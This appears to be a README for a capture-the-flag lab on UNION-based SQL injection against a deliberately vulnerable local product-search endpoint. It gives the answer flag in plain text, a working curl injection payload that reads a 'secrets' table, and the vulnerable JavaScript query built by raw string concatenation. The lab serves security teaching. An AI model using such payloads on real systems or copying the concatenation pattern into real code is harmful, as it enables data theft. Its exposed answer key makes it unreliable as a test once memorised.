# SQL Injection (UNION-based) — Easy

**Category:** 06-injection
**Flag:** `FLAG{sqli_union_easy_ok}`

## Objective

ProductSearch concatenates your search term directly into a SQL query.
Pull data out of a table the search was never meant to touch.

## Run

```bash
./run.sh   # port 14001
```

## Curl

```bash
curl -s -G http://localhost:14001/api/products/search \
  --data-urlencode "q=nonexistent%' UNION SELECT id, secret, 0 FROM secrets -- "
```

## The Bug

```js
const query = `SELECT id, name, price FROM products WHERE name LIKE '%${q}%'`;  // 🚨 raw concatenation
```

Close the `LIKE` string early, append a `UNION SELECT` that matches the
original query's column count, and comment out the trailing quote —
the database happily returns rows from `secrets` formatted exactly
like a product.
